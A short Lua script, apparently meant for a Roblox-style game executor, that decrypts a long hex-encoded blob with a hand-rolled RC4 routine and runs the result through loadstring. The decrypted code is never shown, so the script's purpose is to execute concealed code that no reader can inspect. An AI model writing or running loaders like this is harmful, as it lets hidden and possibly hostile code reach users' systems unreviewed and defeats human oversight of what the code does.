--[[ ⚓ El Capitan on top ]]
local k="27a97b34d4feecbbad40c38b0ca9034b32bc365fc1cda48429919f6658cc5331"
local d="8df1f8495429200ad2a45411aaef9e96752b7688a1297d919b1f40f68bc551c26c4e73908a06e975491c4037a672cee26425c283dfe407144ee203edf7c898b5994ada7065429ad6840e0779e1b7036b2993d1f786ee3ea04a4f1a305eeb5d742daab3ad88ba25c70f5a527b6b0db41f78cd5beddb906200e2a5bb15b6a22ea6aef6a2795c9047257da5ec26fe801fa03c8c711ed9ddb89bcce6e6bc65c0057574d30ea8279d4705911111b87119cd0a8a3d303ba3607a94ceab0c2aa74d06e775e6194abbb30c9f62142d8b280d3bf7f176b4ed38f72e1569159f98589fdf884a9dd406aabb1112f75fc60da0737e4a96e434100b8b2a6bbd1c4c138705a12f90e2180df00db94454ec078efea7876f6823a470947a19553eee29185ec317612c128cad548409aa63c06c88681cac0735ca68e46f149f51b1124223d55dd833815a8aad34cf0da782480c02bcb158c05a3f72ff518ce0cdb750043d514d6e12d18e0726a7a959c7a41dd721bb9d9b41dd2b4ca3fb2f56e3c7121ede09cb09f551a70ecec1670737c9c23e6109b7136b66358b527bc72af6ca1d98b6927ba89db9ae0904f1f85506d384d1d058ec29401a15654b05f3ed69c7b7f071478af53750ac2ba8c4e0cada351469b46d7f26066a220a488c919427e9a29972166d0c1e615ed33893c57baf01ad536ee74d4adfcbf5f560f771ab78d9075c3c22f728fcf0a9b5b2a17439ac5c3b22bb9bbf89d184e10e6b77b53e294d9fe266"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
